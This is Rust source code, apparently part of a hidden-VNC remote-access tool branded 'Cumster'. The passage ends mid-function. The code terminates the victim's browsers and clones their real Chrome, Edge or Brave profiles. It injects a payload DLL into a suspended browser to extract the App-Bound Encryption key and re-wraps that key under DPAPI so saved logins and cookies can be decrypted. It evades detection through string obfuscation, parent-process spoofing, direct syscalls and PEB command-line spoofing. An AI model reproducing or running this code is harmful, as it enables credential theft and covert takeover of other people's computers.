pub mod paths;
pub mod syscalls;
pub mod desktop;
pub mod window;
pub mod session;

pub use desktop::VirtualDesktop;
pub use window::find_avnc_window;
pub use session::AvncSession;

use anyhow::Result;

#[cfg(windows)]
use windows::Win32::Foundation::{HANDLE, CloseHandle};

#[cfg(windows)]
pub struct JobGuard {
    pub handle: Option<HANDLE>,
    pub terminate_on_drop: bool,
}

#[cfg(windows)]
impl Drop for JobGuard {
    fn drop(&mut self) {
        if let Some(h) = self.handle {
            unsafe {
                if self.terminate_on_drop {
                    tracing::info!("JobGuard: Automatically terminating process tree in job");
                    let _ = windows::Win32::System::JobObjects::TerminateJobObject(h, 0);
                }
                let _ = CloseHandle(h);
            }
        }
}
}


#[cfg(windows)]
fn create_env_block(appdata: Option<&str>, local_appdata: Option<&str>) -> Vec<u16> {
    use std::collections::BTreeMap;
    
    let mut vars: BTreeMap<String, String> = std::env::vars()
        .map(|(k, v)| (k.to_uppercase(), format!("{}={}", k, v)))
        .collect();
        
    if let Some(ad) = appdata {
        vars.insert(obf_macro::obf!("APPDATA").as_str().to_string(), format!("APPDATA={}", ad));
    }
    if let Some(lad) = local_appdata {
        vars.insert(obf_macro::obf!("LOCALAPPDATA").as_str().to_string(), format!("LOCALAPPDATA={}", lad));
    }
    
    let mut block = Vec::with_capacity(vars.values().map(|v| v.len() + 1).sum::<usize>() + 1);
    for v in vars.values() {
        block.extend(v.encode_utf16());
        block.push(0);
    }
    block.push(0);
    block
}

#[cfg(windows)]
fn copy_file_with_sharing(src: &std::path::Path, dst: &std::path::Path) -> std::io::Result<u64> {
    use std::os::windows::fs::OpenOptionsExt;
    
    let mut src_file = std::fs::OpenOptions::new()
        .read(true)
        .share_mode(7) // FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE
        .open(src)?;
        
    let mut dst_file = std::fs::File::create(dst)?;
    
    let mut buffer = vec![0u8; 64 * 1024];
    let mut total = 0;
    loop {
        match std::io::Read::read(&mut src_file, &mut buffer) {
            Ok(0) => break,
            Ok(n) => {
                std::io::Write::write_all(&mut dst_file, &buffer[..n])?;
                total += n as u64;
            }
            Err(ref e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(e) => return Err(e),
        }
    }
    Ok(total)
}

#[cfg(windows)]
fn copy_dir_recursive(src: &std::path::Path, dst: &std::path::Path) {
    if !src.exists() {
        crate::debug_log::log_debug(&format!("copy_dir_recursive: Source path does not exist: {:?}", src));
        return;
    }
    if src.is_file() {
        if let Some(file_name) = src.file_name().and_then(|s| s.to_str()) {
            let file_name_lower = file_name.to_lowercase();
            if file_name_lower.contains("lock") || file_name_lower.contains("singleton") {
                return;
            }
        }
        match copy_file_with_sharing(src, dst) {
            Ok(_) => {}
            Err(e) => {
                crate::debug_log::log_debug(&format!("copy_dir_recursive: Failed to copy file {:?} to {:?}: {:?}", src, dst, e));
            }
        }
        return;
    }
    if let Err(e) = std::fs::create_dir_all(dst) {
        crate::debug_log::log_debug(&format!("copy_dir_recursive: Failed to create target directory {:?}: {:?}", dst, e));
        return;
    }
    if let Ok(entries) = std::fs::read_dir(src) {
        for entry in entries.flatten() {
            let entry_path = entry.path();
            if let Some(file_name) = entry_path.file_name().and_then(|s| s.to_str()) {
                let file_name_lower = file_name.to_lowercase();
                if file_name_lower.contains("lock") || file_name_lower.contains("singleton") {
                    continue;
                }
                if entry_path.is_dir() && (
                    file_name_lower == "cache" ||
                    file_name_lower == "code cache" ||
                    file_name_lower == "gpucache" ||
                    file_name_lower == "service worker" ||
                    file_name_lower == "safe browsing"
                ) {
                    continue;
                }
                let dest_path = dst.join(file_name);
                copy_dir_recursive(&entry_path, &dest_path);
            }
        }
    }
}

#[cfg(windows)]
fn patch_local_state_abe(target_local_state: &std::path::Path, prog_lower: &str) -> anyhow::Result<()> {
    crate::debug_log::log_debug(&format!("patch_local_state_abe: Checking {:?}", target_local_state));
    let content = std::fs::read_to_string(target_local_state)?;
    
    if !content.contains("app_bound_encrypted_key") {
        crate::debug_log::log_debug("patch_local_state_abe: No ABE key found in Local State. Nothing to patch.");
        return Ok(());
    }
    
    crate::debug_log::log_debug("patch_local_state_abe: Found ABE key. We need to extract it via COM and downgrade to DPAPI.");
    
    // We expect abe_payload.dll to be alongside the client.exe
    let exe_path = std::env::current_exe()?;
    let dll_path = exe_path.parent().unwrap().join("abe_payload.dll");
    
    if !dll_path.exists() {
        crate::debug_log::log_debug(&format!("patch_local_state_abe: ERROR - abe_payload.dll not found at {:?}", dll_path));
        return Ok(());
    }

    // Determine correct browser path to launch
    let browser_exe = if prog_lower.contains("chrome") {
        crate::plugins::avnc::paths::resolve_browser_path("chrome.exe")
    } else if prog_lower.contains("msedge") {
        crate::plugins::avnc::paths::resolve_browser_path("msedge.exe")
    } else if prog_lower.contains("brave") {
        crate::plugins::avnc::paths::resolve_browser_path("brave.exe")
    } else {
        return Ok(());
    };

    // Extract the encrypted key and write it to temp for the payload
    let json: serde_json::Value = serde_json::from_str(&content)?;
    if let Some(b64_key) = json.pointer("/os_crypt/app_bound_encrypted_key").and_then(|v| v.as_str()) {
        if let Ok(mut decoded) = base64::Engine::decode(&base64::engine::general_purpose::STANDARD, b64_key) {
            if decoded.len() > 4 {
                decoded.drain(0..4); // Strip 4-byte prefix like "APPB"
                let temp_dir = std::env::temp_dir();
                let enc_file = temp_dir.join("cumster_abe_encrypted.bin");
                if let Err(e) = std::fs::write(&enc_file, &decoded) {
                    crate::debug_log::log_debug(&format!("patch_local_state_abe: Failed to write encrypted key file: {:?}", e));
                    return Ok(());
                }
            } else {
                crate::debug_log::log_debug("patch_local_state_abe: Decoded ABE key too short");
                return Ok(());
            }
        } else {
            crate::debug_log::log_debug("patch_local_state_abe: Failed to decode ABE key from base64");
            return Ok(());
        }
    } else {
        crate::debug_log::log_debug("patch_local_state_abe: Could not parse app_bound_encrypted_key from Local State");
        return Ok(());
    }

    use windows::Win32::System::Threading::{CreateProcessW, PROCESS_INFORMATION, STARTUPINFOW, CREATE_SUSPENDED};
    use windows::Win32::Foundation::{BOOL, HANDLE, CloseHandle};
    use windows::core::{PCWSTR, PWSTR};
    use windows::Win32::System::Memory::{VirtualAllocEx, MEM_COMMIT, MEM_RESERVE, PAGE_READWRITE};
    use windows::Win32::System::Diagnostics::Debug::WriteProcessMemory;
    use windows::Win32::System::Threading::{CreateRemoteThread, WaitForSingleObject, INFINITE};
    use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};

    let mut pi = PROCESS_INFORMATION::default();
    let mut si = STARTUPINFOW::default();
    si.cb = std::mem::size_of::<STARTUPINFOW>() as u32;

    let mut browser_utf16: Vec<u16> = browser_exe.encode_utf16().collect();
    browser_utf16.push(0);

    // Launch suspended browser to bypass path validation
    crate::debug_log::log_debug(&format!("patch_local_state_abe: Launching suspended browser: {}", browser_exe));
    let res = unsafe {
        CreateProcessW(
            PCWSTR(browser_utf16.as_ptr()),
            PWSTR(std::ptr::null_mut()),
            None,
            None,
            BOOL(0),
            CREATE_SUSPENDED,
            None,
            PCWSTR::null(),
            &si,
            &mut pi,
        )
    };

    if res.is_err() {
        crate::debug_log::log_debug("patch_local_state_abe: Failed to launch suspended browser");
        return Ok(());
    }

    // Make sure we kill the process if anything goes wrong
    struct ProcessGuard(HANDLE);
    impl Drop for ProcessGuard {
        fn drop(&mut self) {
            unsafe {
                let _ = windows::Win32::System::Threading::TerminateProcess(self.0, 0);
                let _ = CloseHandle(self.0);
            }
        }
    }
    let _guard = ProcessGuard(pi.hProcess);

    // Inject DLL via standard CreateRemoteThread
    crate::debug_log::log_debug("patch_local_state_abe: Injecting abe_payload.dll");
    let mut dll_path_utf16: Vec<u16> = dll_path.to_string_lossy().encode_utf16().collect();
    dll_path_utf16.push(0);
    let alloc_size = dll_path_utf16.len() * 2;

    unsafe {
        let mem = VirtualAllocEx(pi.hProcess, None, alloc_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if !mem.is_null() {
            let mut bytes_written = 0;
            if WriteProcessMemory(pi.hProcess, mem, dll_path_utf16.as_ptr() as *const _, alloc_size, Some(&mut bytes_written)).is_ok() {
                let kernel32 = GetModuleHandleA(windows::core::s!("kernel32.dll")).unwrap_or_default();
                let load_lib_addr = GetProcAddress(kernel32, windows::core::s!("LoadLibraryW"));
                
                if let Some(load_lib) = load_lib_addr {
                    let h_thread = CreateRemoteThread(
                        pi.hProcess,
                        None,
                        0,
                        Some(std::mem::transmute(load_lib)),
                        Some(mem),
                        0,
                        None
                    );
                    
                    if let Ok(h_thread) = h_thread {
                        crate::debug_log::log_debug("patch_local_state_abe: Thread created, waiting for DLL to finish...");
                        let _ = WaitForSingleObject(h_thread, INFINITE);
                        let _ = CloseHandle(h_thread);
                    }
                }
            }
        }
    }

    // Now check if our DLL successfully dropped the key
    let temp_dir = std::env::temp_dir();
    let key_file = temp_dir.join("cumster_abe_key.bin");
    
    crate::debug_log::log_debug("patch_local_state_abe: Polling for cumster_abe_key.bin to be created by payload...");
    for _ in 0..60 {
        if key_file.exists() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(50));
    }
    
    if key_file.exists() {
        crate::debug_log::log_debug("patch_local_state_abe: SUCCESS! Extracted ABE key.");
        let raw_aes_key = std::fs::read(&key_file)?;
        let _ = std::fs::remove_file(&key_file);

        // Re-encrypt it with standard DPAPI
        use windows::Win32::Security::Cryptography::{CryptProtectData, CRYPT_INTEGER_BLOB, CRYPTPROTECT_UI_FORBIDDEN};
        let mut data_in = CRYPT_INTEGER_BLOB {
            cbData: raw_aes_key.len() as u32,
            pbData: raw_aes_key.as_ptr() as *mut _,
        };
        let mut data_out = CRYPT_INTEGER_BLOB::default();
        
        unsafe {
            if CryptProtectData(&mut data_in, PCWSTR::null(), None, None, None, CRYPTPROTECT_UI_FORBIDDEN, &mut data_out).is_ok() {
                let dpapi_blob = std::slice::from_raw_parts(data_out.pbData, data_out.cbData as usize);
                
                // Chrome's DPAPI format is "DPAPI" + base64(dpapi_blob)
                let mut final_dpapi_key = Vec::from("DPAPI".as_bytes());
                final_dpapi_key.extend_from_slice(dpapi_blob);
                
                let b64_dpapi_key = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, final_dpapi_key);
                
                // Rewrite JSON
                let mut json: serde_json::Value = serde_json::from_str(&content)?;
                if let Some(os_crypt) = json.get_mut("os_crypt").and_then(|v| v.as_object_mut()) {
                    os_crypt.remove("app_bound_encrypted_key");
                    os_crypt.insert("encrypted_key".to_string(), serde_json::Value::String(b64_dpapi_key));
                    
                    // Aster key (Copilot) - just remove it if it exists to prevent issues
                    os_crypt.remove("aster_app_bound_encrypted_key");
                }
                
                std::fs::write(target_local_state, serde_json::to_string(&json)?)?;
                crate::debug_log::log_debug("patch_local_state_abe: Local State successfully patched with DPAPI key!");
            }
        }
    } else {
        crate::debug_log::log_debug("patch_local_state_abe: Failed to extract ABE key (cumster_abe_key.bin not found).");
    }
    
    Ok(())
}

#[cfg(windows)]
fn seed_avnc_profile(prog_lower: &str, target_user_data: &std::path::Path) {
    crate::debug_log::log_debug(&format!("seed_avnc_profile: Started. prog_lower='{}', target_user_data={:?}", prog_lower, target_user_data));
    
    let marker_file = target_user_data.join("seeded_dpapi_v3.marker");
    if marker_file.exists() {
        crate::debug_log::log_debug("seed_avnc_profile: Profile has already been successfully seeded. Skipping.");
        return;
    }

    let local_appdata = match std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str()) {
        Ok(val) => val,
        Err(e) => {
            crate::debug_log::log_debug(&format!("seed_avnc_profile: LOCALAPPDATA env var not found: {:?}", e));
            return;
        }
    };

    let source_user_data = if prog_lower.contains("chrome") {
        std::path::PathBuf::from(&local_appdata).join("Google").join("Chrome").join("User Data")
    } else if prog_lower.contains("msedge") {
        std::path::PathBuf::from(&local_appdata).join("Microsoft").join("Edge").join("User Data")
    } else if prog_lower.contains("brave") {
        std::path::PathBuf::from(&local_appdata).join("BraveSoftware").join("Brave-Browser").join("User Data")
    } else {
        crate::debug_log::log_debug("seed_avnc_profile: Browser program name does not match Chrome, Edge, or Brave. Skipping.");
        return;
    };

    crate::debug_log::log_debug(&format!("seed_avnc_profile: Resolved source_user_data={:?}", source_user_data));

    if !source_user_data.exists() {
        crate::debug_log::log_debug(&format!("seed_avnc_profile: Source user data folder does not exist: {:?}", source_user_data));
        return;
    }

    // Force a fresh copy of the profile since it wasn't seeded yet
    crate::debug_log::log_debug("seed_avnc_profile: Seeding for the first time. Clearing any old partial target user data directory...");
    let _ = std::fs::remove_dir_all(target_user_data);
    let _ = std::fs::create_dir_all(target_user_data);

    // Copy Local State (vital for DPAPI master key decryption)
    let source_local_state = source_user_data.join("Local State");
    let target_local_state = target_user_data.join("Local State");
    if source_local_state.exists() {
        crate::debug_log::log_debug("seed_avnc_profile: Copying Local State file...");
        match copy_file_with_sharing(&source_local_state, &target_local_state) {
            Ok(_) => {
                crate::debug_log::log_debug("seed_avnc_profile: Local State copied successfully. Checking for ABE...");
                // Launch ABE decrypter if needed
                if let Err(e) = patch_local_state_abe(&target_local_state, prog_lower) {
                    crate::debug_log::log_debug(&format!("seed_avnc_profile: ABE patching failed (might not be needed): {:?}", e));
                }
            }
            Err(e) => { crate::debug_log::log_debug(&format!("seed_avnc_profile: Failed to copy Local State: {:?}", e)); }
        }
    } else {
        crate::debug_log::log_debug("seed_avnc_profile: WARNING: Source Local State file not found!");
    }

    // Copy Default directory recursively (excluding Cache/temporary folders and locks/singletons)
    let source_default = source_user_data.join("Default");
    let target_default = target_user_data.join("Default");
    if source_default.exists() {
        crate::debug_log::log_debug(&format!("seed_avnc_profile: Copying Default folder recursively from {:?} to {:?}", source_default, target_default));
        copy_dir_recursive(&source_default, &target_default);
        crate::debug_log::log_debug("seed_avnc_profile: Finished copying Default folder.");
    } else {
        crate::debug_log::log_debug("seed_avnc_profile: WARNING: Source Default folder not found!");
    }

    // Create marker file to indicate success
    if let Ok(_) = std::fs::File::create(&marker_file) {
        crate::debug_log::log_debug("seed_avnc_profile: Successfully created seeded_dpapi_v3.marker file.");
    }
}

#[cfg(windows)]
fn terminate_browser_processes(prog_lower: &str) {
    use windows::Win32::System::Diagnostics::ToolHelp::{CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS};
    use windows::Win32::System::Threading::{OpenProcess, TerminateProcess, PROCESS_TERMINATE};
    use windows::Win32::Foundation::BOOL;

    let target_exe = if prog_lower.contains("chrome") {
        "chrome.exe"
    } else if prog_lower.contains("msedge") {
        "msedge.exe"
    } else if prog_lower.contains("brave") {
        "brave.exe"
    } else {
        return;
    };

    crate::debug_log::log_debug(&format!("terminate_browser_processes: Terminating all processes for {}", target_exe));

    unsafe {
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if let Ok(snapshot) = snapshot {
            if !snapshot.is_invalid() {
                let mut pe32 = PROCESSENTRY32W::default();
                pe32.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
                if Process32FirstW(snapshot, &mut pe32).is_ok() {
                    loop {
                        let name = String::from_utf16_lossy(&pe32.szExeFile);
                        let name_clean = name.trim_matches('\0').to_lowercase();
                        if name_clean == target_exe {
                            crate::debug_log::log_debug(&format!("terminate_browser_processes: Found matching process {} (PID={})", name_clean, pe32.th32ProcessID));
                            if let Ok(h) = OpenProcess(PROCESS_TERMINATE, BOOL(0), pe32.th32ProcessID) {
                                let _ = TerminateProcess(h, 0);
                                let _ = CloseHandle(h);
                            }
                        }
                        if Process32NextW(snapshot, &mut pe32).is_err() {
                            break;
                        }
                    }
                }
                let _ = CloseHandle(snapshot);
            }
        }
    }
}

#[cfg(windows)]
pub fn spawn_isolated_app(
    raw_path: &str,
    job_guard: &mut JobGuard,
    desktop_name: Option<&str>,
) -> Result<(u32, std::path::PathBuf)> {
    crate::debug_log::log_debug(&format!("spawn_isolated_app: Started. raw_path='{}', desktop_name={:?}", raw_path, desktop_name));
    paths::cleanup_old_profiles();

    let expanded_cmdline = paths::expand_env_vars(raw_path);
    let (mut program, mut args) = paths::parse_command_line(&expanded_cmdline);

    if program.to_lowercase().contains("discord\\update.exe")
        && let Some(real_discord) = paths::find_latest_discord_exe() {
            crate::debug_log::log_debug(&format!("spawn_isolated_app: Intercepted Discord launcher, resolved to direct exe: '{}'", real_discord));
            program = real_discord;
            args = Vec::new();
        }

    let resolved_program = paths::resolve_browser_path(&program);
    crate::debug_log::log_debug(&format!("spawn_isolated_app: Spawning isolated program: '{}' with args {:?}", resolved_program, args));

    // Support --isolate parameter to run the isolated, stealthy profile instead of real profile
    let mut use_real_profile = true;
    if let Some(pos) = args.iter().position(|x| x == "--isolate") {
        args.remove(pos);
        use_real_profile = false;
    }

    let local_appdata = std::env::var(obf_macro::obf!("LOCALAPPDATA").as_str())
        .unwrap_or_else(|_| std::env::temp_dir().to_string_lossy().to_string());
    
    // Make the profile directory persistent so that user settings, history, and logins (Gmail, etc.) are saved between sessions
    let avnc_profile_dir = std::path::PathBuf::from(&local_appdata).join(obf_macro::obf!("Cumster").as_str()).join(obf_macro::obf!("avnc_profile").as_str());
    let avnc_appdata = avnc_profile_dir.join(obf_macro::obf!("Roaming").as_str());
    let avnc_localappdata = avnc_profile_dir.join(obf_macro::obf!("Local").as_str());
    let _ = std::fs::create_dir_all(&avnc_appdata);
    let _ = std::fs::create_dir_all(&avnc_localappdata);

    let mut full_cmdline = format!("\"{}\"", resolved_program);
    
    let prog_lower = resolved_program.to_lowercase();
    let is_chromium = prog_lower.contains("chrome") || prog_lower.contains("msedge") || prog_lower.contains("brave");
    
    if is_chromium {
        if use_real_profile {
            terminate_browser_processes(&prog_lower);
            // Wait 500ms for browser processes to release their file locks
            std::thread::sleep(std::time::Duration::from_millis(500));
        } else {
            let user_data = if prog_lower.contains("chrome") {
                avnc_localappdata.join(obf_macro::obf!("Google").as_str()).join(obf_macro::obf!("Chrome").as_str()).join(obf_macro::obf!("User Data").as_str())
            } else if prog_lower.contains("msedge") {
                avnc_localappdata.join(obf_macro::obf!("Microsoft").as_str()).join(obf_macro::obf!("Edge").as_str()).join(obf_macro::obf!("User Data").as_str())
            } else {
                avnc_localappdata.join(obf_macro::obf!("BraveSoftware").as_str()).join(obf_macro::obf!("Brave-Browser").as_str()).join(obf_macro::obf!("User Data").as_str())
            };
            let _ = std::fs::create_dir_all(&user_data);
            seed_avnc_profile(&prog_lower, &user_data);
            args.push(format!("--user-data-dir=\"{}\"", user_data.to_string_lossy()));
        }
        args.push(obf_macro::obf!("--no-first-run").as_str().to_string());
        args.push(obf_macro::obf!("--no-default-browser-check").as_str().to_string());
        args.push(obf_macro::obf!("--no-sandbox").as_str().to_string());
        args.push(obf_macro::obf!("--allow-no-sandbox-job").as_str().to_string());
        args.push(obf_macro::obf!("--test-type").as_str().to_string()); // Suppresses the 'unsupported command-line flag --no-sandbox' warning banner
        args.push(obf_macro::obf!("--disable-3d-apis").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu").as_str().to_string());
        args.push(obf_macro::obf!("--disable-d3d11").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-compositing").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-rasterization").as_str().to_string());
        args.push(obf_macro::obf!("--disable-component-update").as_str().to_string());
        args.push(obf_macro::obf!("--force-device-scale-factor=1").as_str().to_string());
    } else if prog_lower.contains("discord.exe") {
        let user_data = avnc_localappdata.join(obf_macro::obf!("Discord").as_str()).join(obf_macro::obf!("User Data").as_str());
        let _ = std::fs::create_dir_all(&user_data);
        args.push(format!("--user-data-dir=\"{}\"", user_data.to_string_lossy()));
        args.push(obf_macro::obf!("--no-sandbox").as_str().to_string());
        args.push(obf_macro::obf!("--allow-no-sandbox-job").as_str().to_string());
        args.push(obf_macro::obf!("--disable-3d-apis").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu").as_str().to_string());
        args.push(obf_macro::obf!("--disable-d3d11").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-compositing").as_str().to_string());
        args.push(obf_macro::obf!("--disable-gpu-rasterization").as_str().to_string());
        args.push(obf_macro::obf!("--force-device-scale-factor=1").as_str().to_string());
    } else if prog_lower.contains(obf_macro::obf!("firefox.exe").as_str()) {
        let user_data = avnc_localappdata.join(obf_macro::obf!("Mozilla").as_str()).join(obf_macro::obf!("Firefox").as_str()).join(obf_macro::obf!("Profiles").as_str()).join(obf_macro::obf!("cumster").as_str());
        let _ = std::fs::create_dir_all(&user_data);
        
        let user_js_path = user_data.join("user.js");
        let prefs = "user_pref(\"layers.acceleration.disabled\", true);\n\
                     user_pref(\"gfx.direct2d.disabled\", true);\n\
                     user_pref(\"gfx.webrender.all\", false);\n\
                     user_pref(\"gfx.webrender.software\", true);\n\
                     user_pref(\"layout.css.devPixelsPerPx\", \"1.0\");\n";

        let _ = std::fs::write(user_js_path, prefs);

        args.push(obf_macro::obf!("-no-remote").as_str().to_string());
        args.push(obf_macro::obf!("-profile").as_str().to_string());
        args.push(user_data.to_string_lossy().to_string());
    }

    for arg in args {
        full_cmdline.push(' ');
        full_cmdline.push_str(&arg);
    }

    let mut env_block = if is_chromium {
        create_env_block(None, None)
    } else {
        create_env_block(Some(&avnc_appdata.to_string_lossy()), Some(&avnc_localappdata.to_string_lossy()))
    };
    let mut cmdline_utf16: Vec<u16> = full_cmdline.encode_utf16().collect();
    cmdline_utf16.push(0);
    
    let mut resolved_program_utf16: Vec<u16> = resolved_program.encode_utf16().collect();
    resolved_program_utf16.push(0);
    
    let dummy_cmdline = String::from(obf_macro::obf!("\"C:\\Windows\\System32\\explorer.exe\"").as_str());
    let mut dummy_cmdline_utf16: Vec<u16> = dummy_cmdline.encode_utf16().collect();
    dummy_cmdline_utf16.push(0);
    
    use windows::Win32::System::Threading::{CreateProcessW, PROCESS_INFORMATION, NORMAL_PRIORITY_CLASS, STARTF_USESHOWWINDOW, CREATE_UNICODE_ENVIRONMENT, InitializeProcThreadAttributeList, UpdateProcThreadAttribute, DeleteProcThreadAttributeList, CREATE_SUSPENDED};
    use windows::Win32::UI::WindowsAndMessaging::SW_SHOWNORMAL;
    use windows::Win32::System::Threading::{PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, STARTUPINFOEXW};
    use windows::Win32::Foundation::BOOL;
    use windows::core::{PWSTR, PCWSTR};

    // 1. Find explorer.exe to spoof as parent
    let mut parent_handle: Option<HANDLE> = None;
    if desktop_name.is_none() {
        unsafe {
            use windows::Win32::System::Diagnostics::ToolHelp::{CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS};
            use windows::Win32::System::Threading::{OpenProcess, PROCESS_CREATE_PROCESS};
            let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if let Ok(snapshot) = snapshot
                && !snapshot.is_invalid() {
                    let mut pe32 = PROCESSENTRY32W::default();
                    pe32.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
                    if Process32FirstW(snapshot, &mut pe32).is_ok() {
                        loop {
                            let name = String::from_utf16_lossy(&pe32.szExeFile);
                            if name.starts_with(obf_macro::obf!("explorer.exe").as_str())
                                && let Ok(h) = OpenProcess(PROCESS_CREATE_PROCESS, BOOL(0), pe32.th32ProcessID) {
                                    parent_handle = Some(h);
                                    break;
                                }
                            if Process32NextW(snapshot, &mut pe32).is_err() {
                                break;
                            }
                        }
                    }
                    let _ = CloseHandle(snapshot);
                }
        }
    }

    let mut siex = STARTUPINFOEXW::default();
    siex.StartupInfo.cb = std::mem::size_of::<STARTUPINFOEXW>() as u32;
    siex.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
    siex.StartupInfo.wShowWindow = SW_SHOWNORMAL.0 as u16;
    
    let mut _desk_utf16 = Vec::new();
    if let Some(dname) = desktop_name {
        _desk_utf16 = format!("{}\0", dname).encode_utf16().collect();
        siex.StartupInfo.lpDesktop = PWSTR(_desk_utf16.as_mut_ptr());
    }

    let is_virtual_desktop = desktop_name.is_some();
    let mut attr_size = 0;
    let mut attr_list = Vec::new();
    let mut process_flags = NORMAL_PRIORITY_CLASS | CREATE_UNICODE_ENVIRONMENT;
    if !is_virtual_desktop {
        process_flags |= CREATE_SUSPENDED;
    }

    if !is_virtual_desktop && parent_handle.is_some() {
        unsafe {
            let _ = InitializeProcThreadAttributeList(windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST::default(), 1, 0, &mut attr_size);
        }
        attr_list = vec![0u8; attr_size];
        let lp_attr_list = windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST(attr_list.as_mut_ptr() as *mut _);
        unsafe {
            if InitializeProcThreadAttributeList(lp_attr_list, 1, 0, &mut attr_size).is_ok()
                && let Some(ref h) = parent_handle
                && UpdateProcThreadAttribute(
                    lp_attr_list,
                    0,
                    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS as usize,
                    Some(h as *const _ as *const std::ffi::c_void),
                    std::mem::size_of::<HANDLE>(),
                    None,
                    None,
                ).is_ok() {
                    siex.lpAttributeList = lp_attr_list;
                    process_flags |= windows::Win32::System::Threading::EXTENDED_STARTUPINFO_PRESENT;
                    tracing::info!("{}", obf_macro::obf!("aVNC: PPID Spoofing enabled (parent: explorer.exe)").as_str());
                }
        }
    }

    let mut pi = PROCESS_INFORMATION::default();

    crate::debug_log::log_debug(&format!("spawn_isolated_app: Calling CreateProcessW. cmdline='{}', flags=0x{:X}", full_cmdline, process_flags.0));
    let create_res = unsafe {
        CreateProcessW(
            PCWSTR(resolved_program_utf16.as_ptr()),
            PWSTR(if is_virtual_desktop { cmdline_utf16.as_mut_ptr() } else { dummy_cmdline_utf16.as_mut_ptr() }),
            None,
            None,
            BOOL(0),
            process_flags,
            Some(env_block.as_mut_ptr() as *const _),
            PCWSTR::null(),
            &siex.StartupInfo,
            &mut pi,
        )
    };
    
    if let Some(h) = parent_handle {
        unsafe { let _ = CloseHandle(h); }
    }
    
    if process_flags & windows::Win32::System::Threading::EXTENDED_STARTUPINFO_PRESENT != windows::Win32::System::Threading::PROCESS_CREATION_FLAGS(0) {
        let lp_attr_list = windows::Win32::System::Threading::LPPROC_THREAD_ATTRIBUTE_LIST(attr_list.as_mut_ptr() as *mut _);
        unsafe { DeleteProcThreadAttributeList(lp_attr_list); }
    }
    
    match &create_res {
        Ok(_) => {
            crate::debug_log::log_debug(&format!("spawn_isolated_app: CreateProcessW SUCCESS. dwProcessId={}, dwThreadId={}", pi.dwProcessId, pi.dwThreadId));
        }
        Err(e) => {
            crate::debug_log::log_debug(&format!("spawn_isolated_app: CreateProcessW FAILED: {:?}", e));
        }
    }
    create_res.map_err(|e| anyhow::anyhow!("CreateProcessW failed: {}", e))?;
    
    if !is_virtual_desktop {
        unsafe {
            // PEB Spoofing for Command Line
            use windows::Win32::System::Diagnostics::Debug::{ReadProcessMemory, WriteProcessMemory};
            use windows::Win32::System::Memory::{VirtualAllocEx, MEM_COMMIT, MEM_RESERVE, PAGE_READWRITE};
            
            let ssn = syscalls::syscalls::get_ssn_by_name(obf_macro::obf!("NtQueryInformationProcess").as_str());
            if ssn != 0 {
                let stub = syscalls::syscalls::create_syscall_stub(ssn);
                if !stub.is_null() {
                    let nt_query_information_process: unsafe extern "system" fn(
                        HANDLE, u32, *mut std::ffi::c_void, u32, *mut u32
                    ) -> i32 = std::mem::transmute(stub);

                    let mut pbi = syscalls::PROCESS_BASIC_INFORMATION {
                        exit_status: 0,
                        _padding1: 0,
                        peb_base_address: std::ptr::null_mut(),
                        affinity_mask: 0,
                        base_priority: 0,
                        _padding2: 0,
                        unique_process_id: 0,
                        inherited_from_unique_process_id: 0,
                    };
                    
                    let mut ret_len = 0;
                    let status = nt_query_information_process(
                        pi.hProcess,
                        0, // ProcessBasicInformation
                        &mut pbi as *mut _ as *mut std::ffi::c_void,
                        std::mem::size_of::<syscalls::PROCESS_BASIC_INFORMATION>() as u32,
                        &mut ret_len,
                    );

                    if status >= 0 && !pbi.peb_base_address.is_null() {
                        let mut peb = std::mem::MaybeUninit::<syscalls::PEB>::uninit();
                        let mut bytes_read = 0;
                        if ReadProcessMemory(pi.hProcess, pbi.peb_base_address as *const _, peb.as_mut_ptr() as *mut _, std::mem::size_of::<syscalls::PEB>(), Some(&mut bytes_read)).is_ok() {
                            let peb = peb.assume_init();
                            if !peb.process_parameters.is_null() {
                                let mut params = std::mem::MaybeUninit::<syscalls::RTL_USER_PROCESS_PARAMETERS>::uninit();
                                if ReadProcessMemory(pi.hProcess, peb.process_parameters as *const _, params.as_mut_ptr() as *mut _, std::mem::size_of::<syscalls::RTL_USER_PROCESS_PARAMETERS>(), Some(&mut bytes_read)).is_ok() {
                                    let mut params = params.assume_init();
                                    
                                    let real_byte_len = ((cmdline_utf16.len() - 1) * 2) as u16;
                                    let mut bytes_written = 0;
                                    
                                    // SOTA Memory Allocation for real command line
                                    let alloc_size = real_byte_len as usize + 2;
                                    let new_cmdline_mem = VirtualAllocEx(pi.hProcess, None, alloc_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                                    
                                    if !new_cmdline_mem.is_null() {
                                        let _ = WriteProcessMemory(
                                            pi.hProcess,
                                            new_cmdline_mem,
                                            cmdline_utf16.as_ptr() as *const _,
                                            alloc_size,
                                            Some(&mut bytes_written)
                                        );
                                        
                                        params.command_line.buffer = new_cmdline_mem as *mut u16;
                                        params.command_line.length = real_byte_len;
                                        params.command_line.maximum_length = real_byte_len + 2;
                                        
                                        // Overwrite the UNICODE_STRING inside RTL_USER_PROCESS_PARAMETERS
                                        let p_cmdline = peb.process_parameters as usize + 0x70; // Offset of CommandLine in x64
